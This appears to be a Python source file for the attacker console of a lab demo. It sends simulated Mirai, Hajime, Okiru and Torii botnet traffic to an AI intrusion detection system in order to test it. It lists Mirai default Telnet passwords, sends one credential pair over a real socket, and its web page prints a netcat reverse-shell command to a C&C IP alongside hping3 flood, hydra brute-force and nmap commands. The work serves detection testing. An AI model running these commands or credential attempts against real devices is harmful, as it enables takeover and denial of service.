"""
BÊN 1 (KẺ TẤN CÔNG - ATTACKER / RED TEAM BOTNET CONSOLE):
Mô phỏng hành vi tấn công của 4 họ mã độc Botnet IoT (Mirai, Hajime, Okiru, Torii) nhắm vào Thiết bị IoT Nạn nhân.
Hỗ trợ:
1. Giao diện Web Red Team Attack Console tại cổng 9090 (hoặc chạy từ Laptop thứ 2 qua mạng LAN/Wi-Fi).
2. Chế độ CLI tự động (--auto-demo [--include-okiru]) để thực thi tuần tự các kịch bản và ghi nhận phản hồi từ AI NIDS.
"""

import os
import sys
import time
import json
import socket
import random
import argparse
import urllib.request
import threading
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
from datetime import datetime

try:
    from live_demo.ssrf_guard import safe_urlopen, validate_target_url
except ImportError:
    from ssrf_guard import safe_urlopen, validate_target_url

MAX_BODY_BYTES = 1_048_576

def _parse_port(val) -> int:
    """Validate a port number 1..65535 (ponytail round-2 #6)."""
    if isinstance(val, bool):
        raise ValueError("Invalid port: must be an integer")
    try:
        port = int(val)
    except (TypeError, ValueError):
        raise ValueError(f"Invalid port: {val!r} (must be an integer)") from None
    if not (1 <= port <= 65535):
        raise ValueError(f"Port out of range (1..65535): {port}")
    return port


GUARDIAN_URL = os.environ.get("GUARDIAN_URL", "http://127.0.0.1:5000")
VICTIM_HOST = os.environ.get("VICTIM_HOST", "127.0.0.1")
VICTIM_TELNET_PORT = _parse_port(os.environ.get("VICTIM_TELNET_PORT", 2323))
ATTACKER_PORT = _parse_port(os.environ.get("ATTACKER_PORT", 9090))

attack_history_lock = threading.Lock()
attack_history = []

# Canonical 5 scenarios preserve the published 23/28 -> 27/28 -> 28/28 demo benchmark.
CANONICAL_SCENARIO_IDS = (
    "mirai_port_scan",
    "mirai_bruteforce",
    "torii_cnc",
    "hajime_ddos",
    "benign_traffic",
)
SCENARIO_IDS = CANONICAL_SCENARIO_IDS + ("okiru_scan",)


def _validate_guardian_url(url: str) -> str:
    """Chỉ cho phép http/https tới localhost/private LAN đã resolve DNS sạch (chống SSRF & redirect)."""
    return validate_target_url(url, default_url=GUARDIAN_URL)


def send_flow_to_target(flow_payload, target_guardian_url=None):
    """Bắn gói tin thực tế tới cổng thiết bị IoT (nếu có) và gửi luồng qua Trạm gác AI NIDS."""
    base = _validate_guardian_url(target_guardian_url or GUARDIAN_URL)
    if base.endswith("/api/inspect_flow"):
        url = base
    else:
        url = base + "/api/inspect_flow"

    # Mở kết nối socket thật tới cổng Telnet 2323 của Victim nếu nhắm vào cổng 2323
    if int(flow_payload.get("id.resp_p", 0)) == VICTIM_TELNET_PORT:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            s.connect((VICTIM_HOST, VICTIM_TELNET_PORT))
            s.sendall(b"root\r\nvizxv\r\n")
            s.close()
        except Exception:
            pass

    req = urllib.request.Request(
        url,
        data=json.dumps(flow_payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST"
    )
    with safe_urlopen(req, timeout=3, default_url=GUARDIAN_URL) as resp:
        res = json.loads(resp.read().decode("utf-8"))
        with attack_history_lock:
            attack_history.insert(0, res)
            if len(attack_history) > 60:
                attack_history.pop()
        return res


def _safe_send_flow(flow, guardian_url):
    try:
        return send_flow_to_target(flow, guardian_url)
    except Exception as exc:
        err_entry = {
            "time": datetime.now().strftime("%H:%M:%S"),
            "src_ip": str(flow.get("src_ip", "")).split()[0],
            "dst_port": flow.get("id.resp_p", 0),
            "conn_state": flow.get("conn_state", "-"),
            "prediction": "ERROR",
            "behavior": "SEND_FAILED",
            "confidence": "0.0%",
            "action": "ERROR",
            "error": str(exc),
        }
        with attack_history_lock:
            attack_history.insert(0, err_entry)
            if len(attack_history) > 60:
                attack_history.pop()
        return err_entry


def launch_scenario(scenario_name, attacker_ip="192.168.1.105 (Attacker-Kali)", guardian_url=None):
    """Thực thi 1 trong 5 kịch bản tấn công Botnet IoT hoặc gửi lưu lượng Benign đối chứng."""
    results = []
    if scenario_name == "mirai_port_scan":
        # Kịch bản 1: Quét cổng ngang tìm kiếm thiết bị mở Telnet/SSH/ADB/HTTP
        scan_ports = [23, 2323, 22, 80, 5555, 8080, 7547, 37215]
        for p in scan_ports:
            flow = {
                "src_ip": attacker_ip,
                "src_port": random.randint(32000, 61000),
                "dst_ip": "192.168.1.50",
                "id.resp_p": p,
                "proto": "tcp",
                "duration": 0.0,
                "orig_bytes": 0,
                "resp_bytes": 0,
                "orig_pkts": 1,
                "orig_ip_bytes": 60,
                "resp_pkts": 0,
                "resp_ip_bytes": 0,
                "conn_state": "S0",
                "history": "S"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.08)

    elif scenario_name == "mirai_bruteforce":
        # Kịch bản 2: Dò mật khẩu mặc định Telnet cổng 2323 (root:vizxv, admin:admin...)
        creds = ["root:vizxv", "admin:admin", "root:xc3511", "support:support", "user:user", "root:123456"]
        for cred in creds:
            flow = {
                "src_ip": attacker_ip,
                "src_port": random.randint(40000, 60000),
                "dst_ip": "192.168.1.50",
                "id.resp_p": 2323,
                "proto": "tcp",
                "duration": round(random.uniform(0.08, 0.25), 3),
                "orig_bytes": random.randint(32, 64),
                "resp_bytes": random.randint(64, 128),
                "orig_pkts": random.randint(4, 7),
                "orig_ip_bytes": random.randint(200, 320),
                "resp_pkts": random.randint(3, 6),
                "resp_ip_bytes": random.randint(180, 280),
                "conn_state": "RSTO",
                "history": "ShADar"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.08)

    elif scenario_name == "torii_cnc":
        # Kịch bản 3: Mã độc Torii kết nối C&C ẩn mình (beaconing phiên dài, lưu lượng nhỏ cổng 4444/6667/8443)
        for p in [4444, 6667, 4444, 8443]:
            o_bytes = random.randint(48, 160)
            r_bytes = random.randint(32, 96)
            o_pkts = random.randint(3, 6)
            r_pkts = random.randint(2, 5)
            flow = {
                "src_ip": attacker_ip,
                "src_port": random.randint(42000, 59000),
                "dst_ip": "185.220.101.45 (C&C)",
                "id.resp_p": p,
                "proto": "tcp",
                "duration": round(random.uniform(2.5, 12.0), 3),
                "orig_bytes": o_bytes,
                "resp_bytes": r_bytes,
                "orig_pkts": o_pkts,
                "orig_ip_bytes": o_bytes + o_pkts * 52,
                "resp_pkts": r_pkts,
                "resp_ip_bytes": r_bytes + r_pkts * 52,
                "conn_state": "SF",
                "history": "ShADadFf"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.08)

    elif scenario_name == "hajime_ddos":
        # Kịch bản 4: Tấn công DDoS SYN Flood dồn dập
        for _ in range(10):
            flow = {
                "src_ip": attacker_ip,
                "src_port": random.randint(10000, 65000),
                "dst_ip": "192.168.1.50",
                "id.resp_p": 80,
                "proto": "tcp",
                "duration": 0.0,
                "orig_bytes": 0,
                "resp_bytes": 0,
                "orig_pkts": 120,
                "orig_ip_bytes": 4800,
                "resp_pkts": 0,
                "resp_ip_bytes": 0,
                "conn_state": "S0",
                "history": "S"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.05)

    elif scenario_name == "okiru_scan":
        # Kịch bản 5: Biến thể Okiru quét cổng TCP SYN nhắm vào Telnet & lỗ hổng router IoT (Huawei/Realtek)
        okiru_ports = [23, 2323, 37215, 52869, 80, 8080]
        for p in okiru_ports:
            pkt_len = random.choice([40, 44, 60])
            flow = {
                "src_ip": attacker_ip,
                "src_port": random.randint(33000, 62000),
                "dst_ip": "192.168.1.50",
                "id.resp_p": p,
                "proto": "tcp",
                "duration": 0.0,
                "orig_bytes": 0,
                "resp_bytes": 0,
                "orig_pkts": 1,
                "orig_ip_bytes": pkt_len,
                "resp_pkts": 0,
                "resp_ip_bytes": 0,
                "conn_state": "S0",
                "history": "S"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.08)

    elif scenario_name == "benign_traffic":
        # Gửi lưu lượng thiết bị IoT hợp lệ để đối chứng
        for p in [443, 123, 53, 8088]:
            rb = random.randint(1800, 2600) if p == 8088 else random.randint(160, 720)
            rp = random.randint(4, 7) if p == 8088 else random.randint(3, 9)
            flow = {
                "src_ip": "192.168.1.20 (SmartHome-User)",
                "src_port": random.randint(45000, 60000),
                "dst_ip": "192.168.1.50",
                "id.resp_p": p,
                "proto": "udp" if p in [53, 123] else "tcp",
                "duration": round(random.uniform(0.15, 2.50), 3),
                "orig_bytes": random.randint(85, 340),
                "resp_bytes": rb,
                "orig_pkts": random.randint(3, 8),
                "orig_ip_bytes": random.randint(165, 520),
                "resp_pkts": rp,
                "resp_ip_bytes": rb + rp * 52,
                "conn_state": "SF",
                "history": "ShADadFf" if p not in [53, 123] else "Dd"
            }
            results.append(_safe_send_flow(flow, guardian_url))
            time.sleep(0.08)

    return results


class _BoundedThreadingHTTPServer(ThreadingHTTPServer):
    """ThreadingHTTPServer with a hard cap on concurrent request threads
    (ponytail round-2 #5). When the cap (64) is hit, the connection is
    closed immediately instead of spawning another thread, so a flood of
    slow connections cannot exhaust threads/memory."""
    _request_semaphore = threading.BoundedSemaphore(64)

    def process_request(self, request, client_address):
        if not self._request_semaphore.acquire(blocking=False):
            try:
                request.close()
            except Exception:
                pass
            return
        try:
            super().process_request(request, client_address)
        except Exception:
            self._request_semaphore.release()
            raise

    def process_request_thread(self, request, client_address):
        try:
            super().process_request_thread(request, client_address)
        finally:
            self._request_semaphore.release()


class AttackerWebHandler(BaseHTTPRequestHandler):
    # Socket timeout per connection (ponytail round-2 #5).
    timeout = 10

    def log_message(self, format, *args):
        pass

    def do_GET(self):
        if self.path == "/api/history":
            with attack_history_lock:
                history_snap = list(attack_history)
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.end_headers()
            self.wfile.write(json.dumps(history_snap, ensure_ascii=False).encode("utf-8"))
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        html = f"""<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <title>Red Team Botnet Attack Simulator - Bên 1 (Kẻ Tấn Công)</title>
    <style>
        body {{ font-family: 'Consolas', 'Segoe UI', monospace; background: #0c0a09; color: #f8fafc; margin: 0; padding: 24px; }}
        .container {{ max-width: 980px; margin: 0 auto; }}
        .header {{ background: #1c1917; border: 1px solid #dc2626; padding: 18px 24px; border-radius: 12px; display: flex; justify-content: space-between; align-items: center; }}
        .grid {{ display: grid; grid-template-columns: repeat(2, 1fr); gap: 16px; margin-top: 20px; }}
        .card {{ background: #1c1917; border: 1px solid #292524; padding: 18px; border-radius: 10px; }}
        .card h3 {{ margin-top: 0; color: #f87171; font-size: 16px; }}
        .card p {{ color: #a8a29e; font-size: 13px; line-height: 1.5; }}
        .btn {{ width: 100%; padding: 12px; border: none; border-radius: 8px; font-weight: 700; cursor: pointer; font-size: 14px; margin-top: 8px; }}
        .btn-atk {{ background: #dc2626; color: white; }}
        .btn-atk:hover {{ background: #b91c1c; }}
        .btn-ben {{ background: #10b981; color: #052e16; }}
        .input-bar {{ background: #1c1917; padding: 14px 18px; border-radius: 10px; margin-top: 16px; display: flex; gap: 12px; align-items: center; border: 1px solid #292524; }}
        input {{ background: #0c0a09; border: 1px solid #44403c; color: #38bdf8; padding: 8px 12px; border-radius: 6px; font-family: monospace; }}
        .console {{ background: #000000; border: 1px solid #292524; border-radius: 10px; padding: 16px; margin-top: 20px; height: 280px; overflow-y: auto; font-size: 13px; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div>
                <h2 style="margin:0; color:#ef4444;">⚔️ BÊN 1: RED TEAM IoT BOTNET SIMULATOR (MIRAI / HAJIME / OKIRU / TORII)</h2>
                <p style="margin:4px 0 0 0; color:#a8a29e; font-size:13px;">Bảng điều khiển phát động tấn công kiểm thử xâm nhập sang Thiết bị IoT & Trạm Gác AI NIDS</p>
            </div>
            <span style="background:#dc2626; padding:6px 12px; border-radius:6px; font-weight:700; font-size:12px;">RED TEAM CONSOLE</span>
        </div>

        <div class="input-bar">
            <span>IP Giả lập của Kẻ tấn công:</span>
            <input type="text" id="atkIp" value="192.168.1.105 (Kali-Botnet)" style="width:240px;">
            <span>URL Trạm Gác AI (Laptop 2):</span>
            <input type="text" id="guardianUrl" value="{GUARDIAN_URL}" style="width:240px;">
        </div>

        <div class="grid">
            <div class="card">
                <h3>1. Quét cổng ngang (Mirai/Hajime Port Scan)</h3>
                <p>Tương đương lệnh: <code>nmap -sS -p 22,23,2323,80,5555,8080</code><br>Gửi cờ TCP SYN (S0, resp_bytes=0) dò tìm thiết bị IoT mở cổng Telnet/ADB.</p>
                <button class="btn btn-atk" onclick="runAttack('mirai_port_scan')">🚀 PHÁT ĐỘNG QUÉT CỔNG MIRAI (8 LUỒNG)</button>
            </div>
            <div class="card">
                <h3>2. Dò mật khẩu Telnet (Mirai Brute-Force)</h3>
                <p>Tương đương lệnh: <code>hydra -L users.txt -P mirai.txt telnet://target:2323</code><br>Thử liên tiếp các cặp tài khoản mặc định (root:vizxv, admin:admin...).</p>
                <button class="btn btn-atk" onclick="runAttack('mirai_bruteforce')">🔑 PHÁT ĐỘNG TẤN CÔNG BRUTE-FORCE TELNET</button>
            </div>
            <div class="card">
                <h3>3. Kết nối máy chủ C&C (Torii Botnet Beaconing)</h3>
                <p>Tương đương lệnh: <code>nc 185.220.101.45 4444 -e /bin/sh</code><br>Thiết bị nhiễm mã độc mở kết nối ngược về máy chủ điều khiển C&C.</p>
                <button class="btn btn-atk" onclick="runAttack('torii_cnc')">📡 PHÁT ĐỘNG KẾT NỐI C&C TORII BOTNET</button>
            </div>
            <div class="card">
                <h3>4. Tấn công từ chối dịch vụ (Hajime DDoS SYN Flood)</h3>
                <p>Tương đương lệnh: <code>hping3 -S --flood -p 80 target</code><br>Bắn dồn dập các gói tin SYN làm tràn bảng kết nối của thiết bị IoT.</p>
                <button class="btn btn-atk" onclick="runAttack('hajime_ddos')">💥 PHÁT ĐỘNG TẤN CÔNG DDoS SYN FLOOD</button>
            </div>
            <div class="card" style="grid-column: span 2;">
                <h3>5. Biến thể Okiru Quét Cổng Router &amp; Telnet (Okiru IoT-23 Scan)</h3>
                <p>Tương đương lệnh: <code>nmap -sS -p 23,2323,37215,52869,80,8080 target</code><br>Mô phỏng lưu lượng quét ngang của họ mã độc Okiru (lớp thứ 7 trong mô hình 23 kịch bản) với gói SYN đơn lẻ.</p>
                <button class="btn btn-atk" onclick="runAttack('okiru_scan')">🦠 PHÁT ĐỘNG QUÉT CỔNG OKIRU (6 LUỒNG)</button>
            </div>
        </div>

        <div style="margin-top:14px;">
            <button class="btn btn-ben" onclick="runAttack('benign_traffic')">✅ GỬI LƯU LƯỢNG NGƯỜI DÙNG HỢP LỆ (BENIGN TRAFFIC ĐỐI CHỨNG)</button>
        </div>

        <div class="console" id="logBox">
            <div style="color:#64748b;">[*] Sẵn sàng phát động kịch bản kiểm thử xâm nhập...</div>
        </div>
    </div>

    <script>
        function escapeHtml(str) {{
            if (str === null || str === undefined) return '';
            return String(str)
                .replace(/&/g, '&amp;')
                .replace(/</g, '&lt;')
                .replace(/>/g, '&gt;')
                .replace(/"/g, '&quot;')
                .replace(/'/g, '&#39;');
        }}

        async function runAttack(scenario) {{
            const atkIp = document.getElementById('atkIp').value.trim();
            const guardianUrl = document.getElementById('guardianUrl').value.trim();
            const logBox = document.getElementById('logBox');
            logBox.innerHTML = `<div style="color:#fbbf24;">[*] Đang thực thi kịch bản [${{escapeHtml(scenario)}}] từ ${{escapeHtml(atkIp)}}...</div>` + logBox.innerHTML;

            const res = await fetch('/api/launch', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify({{scenario, attacker_ip: atkIp, guardian_url: guardianUrl}})
            }});
            const data = await res.json();
            if (!res.ok || data.status === 'error') {{
                logBox.innerHTML = `<div style="color:#ef4444; margin-bottom:4px;">[LỖI HTTP ${{res.status}}] ${{escapeHtml(data.message || 'Không gửi được yêu cầu tới Guardian')}}</div>` + logBox.innerHTML;
                return;
            }}
            data.results.forEach(r => {{
                const color = r.action === 'BLOCK' ? '#ef4444' : '#4ade80';
                logBox.innerHTML = `<div style="color:${{color}}; margin-bottom:4px;">[${{escapeHtml(r.time)}}] ${{escapeHtml(r.src_ip)}} -> Port ${{escapeHtml(r.dst_port)}} (${{escapeHtml(r.conn_state)}}) | AI Dự đoán: <b>${{escapeHtml(r.prediction)}}</b> | Hành vi: <b>${{escapeHtml(r.behavior)}}</b> (${{escapeHtml(r.confidence)}}) => Phản ứng: <b>[${{escapeHtml(r.action)}}]</b></div>` + logBox.innerHTML;
            }});
        }}
    </script>
</body>
</html>"""
        self.wfile.write(html.encode("utf-8"))

    def _send_json(self, data, status=200):
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.end_headers()
        self.wfile.write(json.dumps(data, ensure_ascii=False).encode("utf-8"))

    def do_POST(self):
        if self.path != "/api/launch":
            self._send_json({"error": "Endpoint not found"}, status=404)
            return
        length_hdr = self.headers.get("Content-Length", "0")
        try:
            length = int(length_hdr)
        except (ValueError, TypeError):
            self._send_json({"status": "error", "message": "Invalid Content-Length", "results": []}, status=400)
            return
        if length < 0:
            self._send_json({"status": "error", "message": "Negative Content-Length", "results": []}, status=400)
            return
        if length > MAX_BODY_BYTES:
            self._send_json({"status": "error", "message": "Payload Too Large", "results": []}, status=413)
            return
        try:
            body = json.loads(self.rfile.read(length).decode("utf-8")) if length > 0 else {}
        except Exception:
            self._send_json({"status": "error", "message": "Invalid JSON", "results": []}, status=400)
            return
        if not isinstance(body, dict):
            self._send_json({"status": "error", "message": "Invalid JSON object", "results": []}, status=400)
            return

        sc = body.get("scenario", "mirai_port_scan")
        # Unknown scenarios must fail loudly instead of returning an empty
        # success (ponytail round-2 #8).
        if sc not in SCENARIO_IDS:
            self._send_json(
                {"status": "error", "message": f"Unknown scenario: {sc}", "results": []},
                status=400,
            )
            return
        ip = body.get("attacker_ip", "192.168.1.105 (Kali-Botnet)")
        raw_url = body.get("guardian_url", GUARDIAN_URL)
        try:
            g_url = _validate_guardian_url(raw_url)
        except ValueError as exc:
            self._send_json({"status": "error", "message": str(exc), "results": []}, status=400)
            return

        try:
            res = launch_scenario(sc, attacker_ip=ip, guardian_url=g_url)
        except Exception as exc:
            self._send_json({"status": "error", "message": f"Guardian unreachable: {exc}", "results": []}, status=502)
            return

        self._send_json({"status": "ok", "results": res})


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Kẻ tấn công - Red Team Botnet Console")
    parser.add_argument("--host", type=str, default="127.0.0.1", help="Địa chỉ host lắng nghe Web Console (mặc định: 127.0.0.1)")
    parser.add_argument("--port", type=_parse_port, default=ATTACKER_PORT, help="Cổng Web Console (mặc định: 9090)")
    parser.add_argument("--guardian-url", type=str, default=GUARDIAN_URL, help="URL Trạm gác AI NIDS")
    parser.add_argument("--victim-ip", type=str, default=VICTIM_HOST, help="Địa chỉ IP của thiết bị IoT nạn nhân")
    parser.add_argument("--victim-telnet-port", type=_parse_port, default=VICTIM_TELNET_PORT, help="Cổng Telnet nạn nhân")
    parser.add_argument("--auto-demo", action="store_true", help="Chạy tự động bộ 5 kịch bản canonical qua CLI và in bảng kết quả")
    parser.add_argument("--include-okiru", action="store_true", help="Khi dùng --auto-demo, chạy thêm kịch bản 5: okiru_scan (lớp thứ 7)")
    args = parser.parse_args()

    ATTACKER_PORT = args.port
    GUARDIAN_URL = _validate_guardian_url(args.guardian_url)
    VICTIM_HOST = args.victim_ip
    VICTIM_TELNET_PORT = args.victim_telnet_port

    if args.auto_demo:
        print("=" * 80)
        print(" CHẠY TỰ ĐỘNG KIỂM THỬ XÂM NHẬP 3 BÊN (ATTACKER -> AI NIDS -> VICTIM IoT)")
        print(f" - Trạm gác AI NIDS: {GUARDIAN_URL}")
        print(f" - Thiết bị IoT đích: {VICTIM_HOST}:{VICTIM_TELNET_PORT}")
        print("=" * 80)
        demo_scenarios = [
            ("benign_traffic", "KỊCH BẢN 0: LƯU LƯỢNG THIẾT BỊ IoT SẠCH (BENIGN)", "192.168.1.20 (SmartHome-User)"),
            ("mirai_port_scan", "KỊCH BẢN 1: MIRAI HORIZONTAL PORT SCAN (QUÉT CỔNG)", "192.168.1.105 (Attacker-Mirai)"),
            ("mirai_bruteforce", "KỊCH BẢN 2: MIRAI TELNET BRUTE-FORCE (DÒ MẬT KHẨU)", "192.168.1.106 (Attacker-Brute)"),
            ("torii_cnc", "KỊCH BẢN 3: TORII BOTNET C&C COMMUNICATION", "192.168.1.107 (Infected-Torii)"),
            ("hajime_ddos", "KỊCH BẢN 4: HAJIME BOTNET DDoS SYN FLOOD", "192.168.1.108 (Attacker-DDoS)"),
        ]
        if args.include_okiru:
            demo_scenarios.append(
                ("okiru_scan", "KỊCH BẢN 5: OKIRU IOT ROUTER & TELNET SCAN", "192.168.1.109 (Attacker-Okiru)")
            )
        for sc_id, title, ip in demo_scenarios:
            print(f"\n>>> Đang chạy: {title}")
            out = launch_scenario(sc_id, attacker_ip=ip, guardian_url=GUARDIAN_URL)
            for r in out:
                print(f"   [{r['time']}] {r['src_ip']} -> Port {r['dst_port']} ({r['conn_state']}) | AI: {r['prediction']} | {r['behavior']} ({r['confidence']}) -> [{r['action']}]")
        sys.exit(0)

    print("=" * 72)
    print(" KHỞI ĐỘNG BÊN 1: GIAO DIỆN KẺ TẤN CÔNG (RED TEAM BOTNET CONSOLE)")
    print(f" - Mở trình duyệt tại         : http://127.0.0.1:{ATTACKER_PORT}")
    print(f" - Kết nối Trạm gác AI NIDS   : {GUARDIAN_URL}")
    print(f" - Thiết bị IoT Nạn nhân đích : {VICTIM_HOST}:{VICTIM_TELNET_PORT}")
    print("=" * 72)
    server = _BoundedThreadingHTTPServer((args.host, ATTACKER_PORT), AttackerWebHandler)
    server.serve_forever()

